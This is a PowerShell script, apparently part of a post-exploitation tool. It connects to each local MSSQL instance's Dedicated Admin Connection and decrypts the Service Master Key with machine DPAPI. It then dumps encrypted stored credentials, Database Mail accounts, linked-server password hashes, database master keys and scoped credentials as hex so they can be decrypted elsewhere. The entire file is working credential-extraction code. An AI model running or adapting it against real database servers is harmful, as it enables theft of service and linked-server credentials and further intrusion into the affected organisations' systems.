# Collects the raw material needed to recover MSSQL stored secrets. The crypto is
# split in two: the Service Master Key (SMK) is a DPAPI blob that can only be
# decrypted on the host (DPAPI master key is local), so that step stays here; the
# symmetric decryption of each secret with the SMK is done by the Python module.
#
# This script therefore only:
#   1. reaches each instance's Dedicated Admin Connection (DAC, loopback only),
#   2. DPAPI-unprotects the SMK to get the Service Key,
#   3. prints the Service Key and every encrypted secret as hex.
#
# Output lines (fields are space-separated, every field hex-encoded so names with
# spaces survive the xp_cmdshell pipe; '-' means an empty field):
#   INST <instance> <servicekey>
#   CRED <instance> <name> <identity> <imageval>
#   MAIL <instance> <name> <smtpctx>                 (names a CRED that is a Database Mail credential)
#   LINK <instance> <srvname> <login> <pwdhash>
#   DMK  <instance> <database> <dmk_eskm>            (DMK encrypted by the SMK)
#   DSC  <instance> <database> <name> <identity> <imageval>  (database-scoped credential)
#   SKIP <instance> <reason>

Add-Type -AssemblyName System.Security

# Output is written to this file (passed by the module) and pulled back whole, instead
# of relying on xp_cmdshell stdout: xp_cmdshell returns output in 255-character rows, so
# any record longer than 255 chars (common once a credential name/identity/password or a
# GUID Database Mail name is involved) would be split mid-hex and silently dropped.
$OutFile = $args[0]

function Hex([byte[]]$b) { if ($b -and $b.Length) { -join ($b | ForEach-Object { $_.ToString('x2') }) } else { '-' } }
function HexStr([string]$s) { if ([string]::IsNullOrEmpty($s)) { '-' } else { Hex ([System.Text.Encoding]::UTF8.GetBytes($s)) } }

$ComputerName = $env:COMPUTERNAME
$SqlInstances = (Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server' -Name InstalledInstances).InstalledInstances

# Connect timeout (seconds) for the local SqlClient connections below. Short on
# purpose: these are loopback/shared-memory connections to a live instance, so a
# few seconds is enough
$ConnectTimeout = 5

# Loops over all existing instances on a MSSQL server. Output is collected rather than
# emitted directly so it can be written to $OutFile in one go below.
$Collected = foreach ($InstanceName in $SqlInstances) {
    $iHex = HexStr $InstanceName

    # Connect to the specific instance over shared memory (lpc:)
    $InstancePart = if ($InstanceName -eq "MSSQLSERVER") { "" } else { "\$InstanceName" }
    $DiscoverString = "Server=lpc:$ComputerName$InstancePart;Trusted_Connection=True;Connect Timeout=$ConnectTimeout"

    # The DAC rarely listens on the default port 1434 (it uses a dynamic port), so we
    # discover its port, then connect straight to it over loopback (always accepted,
    # whatever the bind address). The DAC has no dedicated type in
    # sys.dm_tcp_listener_states (it is just a TSQL listener like the normal one) and no
    # portable column flags it: is_admin_endpoint is absent on some versions (e.g. SQL
    # Server 2025), and with 'remote admin connections' = 1 the DAC binds 0.0.0.0 instead
    # of 127.0.0.1, so neither a type nor an ip_address filter is reliable. The error log
    # records the DAC port at startup/reconfigure ("...established for listening
    # locally/remotely on port N."), independent of the bind address, so we read it there.
    $DacPort = $null
    try {
        $Discover = New-Object System.Data.SqlClient.SqlConnection($DiscoverString)
        $Discover.Open()
        # Current log (0) then previous (1), in case it was recycled. The last matching
        # line wins: it reflects the DAC's current state after any RECONFIGURE.
        foreach ($LogNum in 0, 1) {
            $logReader = (New-Object System.Data.SqlClient.SqlCommand("EXEC sys.xp_readerrorlog $LogNum, 1, N'Dedicated admin connection support was established'", $Discover)).ExecuteReader()
            while ($logReader.Read()) {
                if ([string]$logReader['Text'] -match 'on port (\d+)') { $DacPort = $Matches[1] }
            }
            $logReader.Close()
            if ($DacPort) { break }
        }
        # Fallback: a loopback-bound DAC row. Covers a recycled error log while
        # 'remote admin connections' = 0 (DAC local-only).
        if (-not $DacPort) {
            $DacPort = (New-Object System.Data.SqlClient.SqlCommand("SELECT TOP 1 port FROM sys.dm_tcp_listener_states WHERE is_ipv4 = 1 AND ip_address = '127.0.0.1'", $Discover)).ExecuteScalar()
        }
        $Discover.Close()
    }
    catch {
        Write-Output "SKIP $iHex $(HexStr ("Instance '" + $InstanceName + "' is not reachable, skipping."))";
        continue
    }

    # No DAC port found means the DAC is simply not enabled/listening; say so instead
    # of printing a misleading 'Couldn't open DAC (port )' below.
    if (-not $DacPort) {
        Write-Output "SKIP $iHex $(HexStr ("DAC is not enabled on instance '" + $InstanceName + "', skipping."))";
        continue
    }

    # Connect to the instance via the DAC
    try {
        $Conn = New-Object System.Data.SqlClient.SqlConnection("Server=tcp:127.0.0.1,$DacPort;Trusted_Connection=True;Connect Timeout=$ConnectTimeout")
        $Conn.Open()
    }
    catch { 
        Write-Output "SKIP $iHex $(HexStr ("Couldn't open DAC on instance '" + $InstanceName + "' (port " + $DacPort + "), skipping."))"; 
        continue
    }

    # Read the machine-DPAPI copy of the SMK and unprotect it to obtain the Service Key.
    $reader = (New-Object System.Data.SqlClient.SqlCommand("SELECT crypt_property FROM sys.key_encryptions WHERE key_id=102 AND thumbprint=0x0300000001", $Conn)).ExecuteReader()
    if (-not $reader.Read()) { 
        $reader.Close(); $Conn.Close(); Write-Output "SKIP $iHex $(HexStr 'No Service Master Key found, skipping.')"; 
        continue
    }
    [byte[]]$Smk = $reader["crypt_property"]
    $reader.Close()
    $Smk = $Smk[8..($Smk.Length - 1)]
    $RegPath = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL").$InstanceName
    [byte[]]$Entropy = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$RegPath\Security").Entropy
    try {
        $ServiceKey = [System.Security.Cryptography.ProtectedData]::Unprotect($Smk, $Entropy, [System.Security.Cryptography.DataProtectionScope]::LocalMachine)
    }
    catch { 
        $Conn.Close(); Write-Output "SKIP $iHex $(HexStr ("Couldn't decrypt the Service Master Key for '" + $InstanceName + "', skipping."))"; 
        continue
    }
    Write-Output "INST $iHex $(Hex $ServiceKey)"

    # Dumps system credentials including SQL server credentials, SQL agent proxies, Database mails)
    $MailMap = @{}
    try {
        $mm = (New-Object System.Data.SqlClient.SqlCommand("SELECT s.credential_id, s.servername, s.port, a.name AS account FROM msdb.dbo.sysmail_server s JOIN msdb.dbo.sysmail_account a ON s.account_id = a.account_id WHERE s.credential_id IS NOT NULL", $Conn)).ExecuteReader()
        while ($mm.Read()) { $MailMap[[int]$mm['credential_id']] = ("{0}:{1} ({2})" -f [string]$mm['servername'], [string]$mm['port'], [string]$mm['account']) }
        $mm.Close()
    }
    catch { }

    # Dumps systemc
    $cr = (New-Object System.Data.SqlClient.SqlCommand("SELECT c.credential_id, c.name, c.credential_identity, ov.imageval FROM sys.credentials c JOIN sys.sysobjvalues ov ON c.credential_id = ov.objid WHERE ov.valclass = 28 AND ov.valnum = 2", $Conn)).ExecuteReader()
    while ($cr.Read()) {
        $nameHex = HexStr ([string]$cr['name'])
        Write-Output "CRED $iHex $nameHex $(HexStr ([string]$cr['credential_identity'])) $(Hex ([byte[]]$cr['imageval']))"
        if ($MailMap.ContainsKey([int]$cr['credential_id'])) {
            Write-Output "MAIL $iHex $nameHex $(HexStr $MailMap[[int]$cr['credential_id']])"
        }
    }
    $cr.Close()

    # Dumps linked server credentials
    $ls = (New-Object System.Data.SqlClient.SqlCommand("SELECT srv.srvname, l.name, l.pwdhash FROM master.sys.syslnklgns l JOIN master.sys.sysservers srv ON l.srvid = srv.srvid WHERE LEN(l.pwdhash) > 0", $Conn)).ExecuteReader()
    while ($ls.Read()) {
        Write-Output "LINK $iHex $(HexStr ([string]$ls['srvname'])) $(HexStr ([string]$ls['name'])) $(Hex ([byte[]]$ls['pwdhash']))"
    }
    $ls.Close()

    # Dumps database scoped credentials
    $dbReader = (New-Object System.Data.SqlClient.SqlCommand("SELECT name FROM sys.databases WHERE state_desc = 'ONLINE' AND database_id <> 2", $Conn)).ExecuteReader()
    $Databases = @()
    while ($dbReader.Read()) { $Databases += [string]$dbReader['name'] }
    $dbReader.Close()

    foreach ($Database in $Databases) {
        try { $Conn.ChangeDatabase($Database) } catch { continue }

        $sc = (New-Object System.Data.SqlClient.SqlCommand("SELECT cc.name, cc.credential_identity, ov.imageval FROM sys.database_scoped_credentials cc JOIN sys.sysobjvalues ov ON ov.objid = cc.credential_id WHERE ov.valclass = 28 AND ov.valnum = 2", $Conn)).ExecuteReader()
        $Scoped = @()
        while ($sc.Read()) { $Scoped += , @([string]$sc['name'], [string]$sc['credential_identity'], (Hex ([byte[]]$sc['imageval']))) }
        $sc.Close()
        if ($Scoped.Count -eq 0) { continue }

        $dmk = (New-Object System.Data.SqlClient.SqlCommand("SELECT TOP 1 crypt_property FROM sys.key_encryptions WHERE key_id = 101 AND crypt_type = 'ESKM'", $Conn)).ExecuteReader()
        $DmkHex = '-'
        if ($dmk.Read()) { $DmkHex = Hex ([byte[]]$dmk['crypt_property']) }
        $dmk.Close()

        $dHex = HexStr $Database
        Write-Output "DMK $iHex $dHex $DmkHex"
        foreach ($s in $Scoped) { Write-Output "DSC $iHex $dHex $(HexStr $s[0]) $(HexStr $s[1]) $($s[2])" }
    }

    $Conn.Close()
}

# Write every collected line to $OutFile as UTF-8 without BOM (all content is ASCII hex),
# so the module can read it back verbatim. Fall back to stdout if no file was given.
if ($OutFile) {
    [System.IO.File]::WriteAllLines($OutFile, [string[]]$Collected, (New-Object System.Text.UTF8Encoding($false)))
}
else {
    $Collected
}
